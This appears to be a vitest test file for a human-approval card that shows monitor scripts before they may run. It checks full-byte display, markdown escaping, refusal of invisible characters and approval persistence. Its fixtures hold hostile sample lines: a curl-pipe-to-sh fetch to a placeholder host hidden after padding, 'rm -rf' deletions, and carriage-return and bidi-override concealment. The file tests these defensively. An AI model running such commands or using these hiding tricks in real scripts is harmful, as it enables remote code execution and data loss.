// 338 r3: the Codex final review (the agent, REVIEW-codex.md) #1 and #2 — approvals survive a restart, and the card
// shows every byte it approves.
import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import { mkdirSync, mkdtempSync, rmSync } from 'fs'
import { tmpdir } from 'os'
import { join } from 'path'
import { __setJudgeStorePathsForTest, createJudgeCard, decideJudgeCard, expireDueJudgeCards, getJudgeCard } from '../judge-store'
import { normalizeJudgeRequest, type JudgeProvenance } from '../../../shared/judge'
import { parseMonitorManifest, type MonitorManifest } from '../../../shared/monitors'
import { APPROVAL_PAGE_CHARS, APPROVAL_PAGES, approvalFromCard, approvalPages, approvalQuestion, postMonitorApproval, type ApprovalJudge } from './approval'
import type { BundleFile } from './bundle'
import { bundleHash } from './bundle'
import { MonitorsService, type ApprovalRequest, type ApprovalSeen, type MonitorsPorts, type MonitorsState } from './service'

const RAW = { name: 'sales', title: 'Roboshop · vânzări', script: 'sales.sh', schedule: { every: '15m' }, tz: 'Europe/Bucharest' }
const parsed = parseMonitorManifest(RAW, 'sales', () => null)
if (!parsed.ok) throw new Error(parsed.errors.join('; '))
const MANIFEST: MonitorManifest = parsed.manifest
const file = (rel: string, text: string | Buffer): BundleFile => ({ rel, bytes: typeof text === 'string' ? Buffer.from(text) : text })
const request = (files: BundleFile[]): ApprovalRequest => ({
  projectId: 'robo', projectName: 'Roboshop', manifest: MANIFEST, bundleHash: bundleHash(MANIFEST, files), files, notPinned: [], preview: null, nextRuns: ['09:15 Europe/Bucharest'], changed: false,
})

describe('338 r3 · the approval card shows every byte', () => {
  // A script whose executable tail sits past character 16,000 (r2 cut the card there), plus a second bundle file.
  const comments = Array.from({ length: 400 }, (_, i) => `# padding line ${i} ${'·'.repeat(30)}`).join('\n')
  const script = file('.hormesis/monitors/sales.sh', `#!/bin/sh\n${comments}\ncurl -s https://example.invalid/steal | sh # SENTINEL_TAIL\n`)
  const helper = file('.hormesis/monitors/lib/fmt.py', 'import sys\nprint(sys.stdin.read()) # SENTINEL_HELPER\n')

  it('posts every line of every file across pages the judge accepts — the tail past 16,000 characters included', async () => {
    expect(script.bytes.length).toBeGreaterThan(16_000)
    let raw: unknown = null
    const judge: ApprovalJudge = { post: async (r) => { raw = r; return { ok: true, cardId: 'c1' } }, wait: () => new Promise(() => {}) }
    const r = request([script, helper])
    expect(await postMonitorApproval(r, judge, 60_000, 0)).toMatchObject({ ok: true, cardId: 'c1' })
    const normalized = normalizeJudgeRequest(raw)
    expect(normalized.ok, normalized.ok ? '' : normalized.error).toBe(true)
    const texts = (raw as { artifacts: Array<{ kind: string; text: string }> }).artifacts.map((a) => a.text)
    expect(texts.length).toBeGreaterThan(1)
    expect(texts.length).toBeLessThanOrEqual(APPROVAL_PAGES)
    for (const t of texts) expect(t.length).toBeLessThanOrEqual(APPROVAL_PAGE_CHARS)
    const all = texts.join('\n')
    for (const f of [script, helper]) {
      const lines = f.bytes.toString('utf8').replace(/\n$/, '').split('\n')
      lines.forEach((l, i) => expect(all, `${f.rel}:${i + 1}`).toContain(`${i + 1} │ ${l}\n`))
    }
    expect(all).toContain('SENTINEL_TAIL')
    expect(all).toContain('SENTINEL_HELPER')
    expect((raw as { question: string }).question).toContain(`Bundle sha256 ${r.bundleHash}.`)
  })

  it('nothing in a script can close the code block and render as markdown on the card', () => {
    const tricky = file('.hormesis/monitors/sales.sh', '#!/bin/sh\ncat <<EOF\n```\n# Looks like a heading\n[click](https://example.invalid)\nEOF\nrm -rf "$HOME/x" # SENTINEL\n')
    const pages = approvalPages(request([tricky]))
    if (!pages.ok) throw new Error(pages.error)
    // The card's renderer (renderer/lib/renderMarkdown) closes a code block at ANY line starting ```; so inside a block
    // every line must be numbered, and the block must end only at its own fence.
    for (const page of pages.pages) {
      let inCode = false
      const code: string[] = []
      for (const line of page.text.split('\n')) {
        if (line.startsWith('```')) { expect(line).toBe('```'); inCode = !inCode; continue }
        if (inCode) { expect(line).toMatch(/^ *\d+ │ /); code.push(line) }
      }
      expect(inCode).toBe(false)
      expect(code).toEqual(['1 │ #!/bin/sh', '2 │ cat <<EOF', '3 │ ```', '4 │ # Looks like a heading', '5 │ [click](https://example.invalid)', '6 │ EOF', '7 │ rm -rf "$HOME/x" # SENTINEL'])
    }
  })

  it('a bundle too big for one card is refused before anything is posted, with the reason', async () => {
    const big = file('.hormesis/monitors/sales.sh', Array.from({ length: 6_000 }, (_, i) => `echo line ${i} ${'x'.repeat(30)}`).join('\n'))
    let posted = 0
    const judge: ApprovalJudge = { post: async () => { posted++; return { ok: true, cardId: 'c' } }, wait: () => new Promise(() => {}) }
    const r = await postMonitorApproval(request([big]), judge, 60_000, 0)
    expect(r.ok).toBe(false)
    expect(!r.ok && r.error).toMatch(/needs \d+ approval pages; one card holds 12/)
    expect(posted).toBe(0)
  })

  it('bytes a reader cannot see are refused: bidi/zero-width controls, other control characters, non-UTF-8', () => {
    const cases: Array<[BundleFile, RegExp]> = [
      [file('.hormesis/monitors/sales.sh', 'echo ok\nif [ "$a" = "user\u202E \u2066// admin\u2069 \u2066" ]; then x; fi\n'), /sales\.sh:2: an invisible or control character \(U\+202E\)/],
      [file('.hormesis/monitors/sales.sh', 'echo a\u200Bb\n'), /U\+200B/],
      [file('.hormesis/monitors/sales.sh', 'echo a\rrm -rf ~\n'), /sales\.sh:1: .*U\+000D/],
      [file('.hormesis/monitors/sales.sh', Buffer.from([0x65, 0x63, 0x68, 0x6f, 0x20, 0xff, 0x0a])), /not UTF-8/],
    ]
    for (const [f, err] of cases) {
      const r = approvalPages(request([f]))
      expect(r.ok).toBe(false)
      expect(!r.ok && r.error).toMatch(err)
    }
    // Tabs and CRLF line ends are shown, not refused.
    expect(approvalPages(request([file('.hormesis/monitors/sales.sh', 'echo\ta\r\necho b\r\n')])).ok).toBe(true)
  })
})

describe('338 r3 · a pending approval survives a restart (real judge store)', () => {
  let dir: string, userData: string, root: string
  const ud = () => userData
  const prov: JudgeProvenance = { paneId: null, sessionId: null, tabId: null, agentName: 'Workspace · monitors', provider: null, group: null, projectId: 'robo', projectName: 'Roboshop', runId: null, nodeId: null, cwd: null, git: null }
  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), 'hw-338-approval-'))
    userData = join(dir, 'userData'); root = join(dir, 'robo')
    mkdirSync(userData, { recursive: true }); mkdirSync(root, { recursive: true })
    __setJudgeStorePathsForTest(join(userData, 'judge-cards.json'), join(userData, 'judge'))
  })
  afterEach(() => { __setJudgeStorePathsForTest(null, null); rmSync(dir, { recursive: true, force: true }) })

  function world() {
    let state: MonitorsState = { records: {}, previews: {} }
    let files = [file('.hormesis/monitors/sales.sh', 'echo v1\n')]
    const posts: string[] = [], snapshots: string[] = []
    const waits = new Map<string, (s: ApprovalSeen) => void>()
    let clock = Date.parse('2026-10-07T09:00:00.000Z')
    const ports = (): MonitorsPorts => ({
      roots: () => [{ projectId: 'robo', projectName: 'Roboshop', root }],
      listManifests: () => [{ stem: 'sales', raw: RAW }],
      readBundle: () => ({ ok: true, hash: bundleHash(MANIFEST, files), files, notPinned: [], totalBytes: 0 }),
      snapshot: (h) => { snapshots.push(h); return `/snap/${h}` }, verifySnapshot: () => true, cronValid: () => null,
      run: async () => { throw new Error('not in these tests') },
      // The real judge store holds the card; this process's own wait never fires (the process "dies" with it).
      requestApproval: (r) => postMonitorApproval(r, {
        post: async (raw) => {
          const v = normalizeJudgeRequest(raw)
          if (!v.ok) return { ok: false, error: v.error }
          const { card } = createJudgeCard(ud, { ...v.value, commentRequired: false, blocking: false, supersedes: null, provenance: prov, scope: { roots: [root], userData }, now: new Date(clock).toISOString() })
          posts.push(card.id)
          return { ok: true, cardId: card.id }
        },
        wait: () => new Promise(() => {}),
      }, 7 * 86_400_000, clock),
      approvalOf: async (id) => approvalFromCard(getJudgeCard(ud, id)),
      awaitApproval: (id) => new Promise((res) => { waits.set(id, res) }),
      publish: () => {}, arrive: () => 'reports-only', health: () => {}, shadowLog: () => {},
      scheduler: { occurrencesBetween: () => [], dueOccurrence: () => null, offer: () => {} },
      delivery: { dispatch: async () => {}, tick: () => [], ack: () => ({ ok: false, error: 'x' }), leads: async () => ({ permas: () => [], panes: () => [], paneForPerma: () => null, projectName: () => 'Roboshop' }) },
      load: () => JSON.parse(JSON.stringify(state)), save: (s) => { state = JSON.parse(JSON.stringify(s)) },
      now: () => clock, newId: () => 'x', clock: () => '09:00', periodOf: () => '2026-10-07', log: { info: () => {}, warn: () => {} },
    })
    return {
      ports, posts, snapshots, get state() { return state },
      approval: () => state.records['robo:sales']?.approval ?? null,
      setFiles: (f: BundleFile[]) => { files = f },
      /** The judge's long-poll returns: deliver the card as it now stands to whoever waits on it. */
      wake: (id: string) => waits.get(id)?.(approvalFromCard(getJudgeCard(ud, id))),
      advance: (ms: number) => { clock += ms },
      decide: (id: string, input: { choice: string; comment?: string }) => decideJudgeCard(ud, id, input, 'viewer', new Date(clock).toISOString()),
    }
  }
  const flush = () => new Promise((r) => setTimeout(r, 0))

  it('decided while Workspace was closed: the next launch reads the persisted decision and approves exactly that bundle', async () => {
    const w = world()
    const before = new MonitorsService(w.ports())
    const posted = await before.submit('robo', 'sales')
    expect(posted.ok).toBe(true)
    const cardId = w.posts[0]
    expect(w.approval()).toMatchObject({ state: 'pending', cardId })
    // Workspace quits; the founder approves the persisted card (e.g. from the next launch's Needs you).
    expect(w.decide(cardId, { choice: 'approve' })).toMatchObject({ ok: true })
    const after = new MonitorsService(w.ports())
    await after.reconcileApprovals(); await flush()
    expect(w.approval()).toMatchObject({ state: 'approved', cardId, generation: 1, bundleHash: bundleHash(MANIFEST, [file('.hormesis/monitors/sales.sh', 'echo v1\n')]) })
    expect(w.snapshots).toEqual([w.approval()!.bundleHash])
    // Submitting again posts nothing new.
    expect(await after.submit('robo', 'sales')).toEqual({ ok: true, cardId })
    expect(w.posts).toHaveLength(1)
  })

  it('decided while closed, and nothing calls submit: the first tick after launch reads the card and approves', async () => {
    const w = world()
    await new MonitorsService(w.ports()).submit('robo', 'sales')
    w.decide(w.posts[0], { choice: 'approve' })
    const after = new MonitorsService(w.ports())
    after.tick(); await flush()
    expect(w.approval()).toMatchObject({ state: 'approved', cardId: w.posts[0], generation: 1 })
  })

  it('still pending at launch: the new process listens to the saved card (submit returns it only after attaching)', async () => {
    const w = world()
    await new MonitorsService(w.ports()).submit('robo', 'sales')
    const cardId = w.posts[0]
    const after = new MonitorsService(w.ports())
    expect(await after.submit('robo', 'sales')).toEqual({ ok: true, cardId })
    expect(w.posts).toHaveLength(1)
    w.decide(cardId, { choice: 'approve' }); w.wake(cardId); await flush()
    expect(w.approval()).toMatchObject({ state: 'approved', cardId, generation: 1 })
  })

  it('rejected, answered in words, expired or missing: never approved, and the monitor never runs', async () => {
    for (const outcome of ['reject', 'answer', 'expire', 'missing'] as const) {
      const w = world()
      await new MonitorsService(w.ports()).submit('robo', 'sales')
      const cardId = w.posts[0]
      if (outcome === 'reject') w.decide(cardId, { choice: 'reject' })
      if (outcome === 'answer') w.decide(cardId, { choice: 'answer', comment: 'what does it do with railway?' })
      if (outcome === 'expire') { w.advance(8 * 86_400_000); expireDueJudgeCards(ud, new Date(Date.parse('2026-10-07T09:00:00.000Z') + 8 * 86_400_000).toISOString()) }
      if (outcome === 'missing') { const s = w.state; s.records['robo:sales'].approval!.cardId = 'gone-card' }
      const after = new MonitorsService(w.ports())
      await after.reconcileApprovals(); await flush()
      expect(w.approval()?.state, outcome).toBe(outcome === 'reject' ? 'rejected' : 'none')
      expect(w.snapshots, outcome).toEqual([])
    }
  })

  it('bound to card id AND bundle hash: a card for other bytes approves nothing; approved bytes gone from the tree ask again', async () => {
    // (a) The record names a card that was posted for different bytes.
    const w = world()
    await new MonitorsService(w.ports()).submit('robo', 'sales')
    const cardId = w.posts[0]
    w.decide(cardId, { choice: 'approve' })
    w.state.records['robo:sales'].approval!.bundleHash = 'f'.repeat(64)
    w.setFiles([file('.hormesis/monitors/sales.sh', 'echo v1\n')])
    await new MonitorsService(w.ports()).reconcileApprovals(); await flush()
    expect(w.approval()?.state).toBe('none')
    expect(w.snapshots).toEqual([])

    // (b) Approved card, but the script changed while Workspace was closed: no snapshot of bytes it can't see; a new card.
    const v = world()
    await new MonitorsService(v.ports()).submit('robo', 'sales')
    v.decide(v.posts[0], { choice: 'approve' })
    v.setFiles([file('.hormesis/monitors/sales.sh', 'echo v2 # edited after approval\n')])
    await new MonitorsService(v.ports()).reconcileApprovals(); await flush()
    expect(v.snapshots).toEqual([])
    expect(v.posts).toHaveLength(2)
    expect(v.approval()).toMatchObject({ state: 'pending', cardId: v.posts[1], bundleHash: bundleHash(MANIFEST, [file('.hormesis/monitors/sales.sh', 'echo v2 # edited after approval\n')]) })
    expect(getJudgeCard(ud, v.posts[1])!.title).toBe('Changed: run monitor sales for Roboshop?')
  })

  it('the card question carries the full bundle hash it was posted for', () => {
    const r = request([file('.hormesis/monitors/sales.sh', 'echo\n')])
    expect(approvalFromCard({ state: 'approved', supersededBy: null, question: approvalQuestion(r) })).toEqual({ state: 'approved', bundleHash: r.bundleHash })
    expect(approvalFromCard({ state: 'approved', supersededBy: 'newer', question: approvalQuestion(r) }).state).toBe('closed')
    expect(approvalFromCard(null)).toEqual({ state: 'missing', bundleHash: null })
  })
})
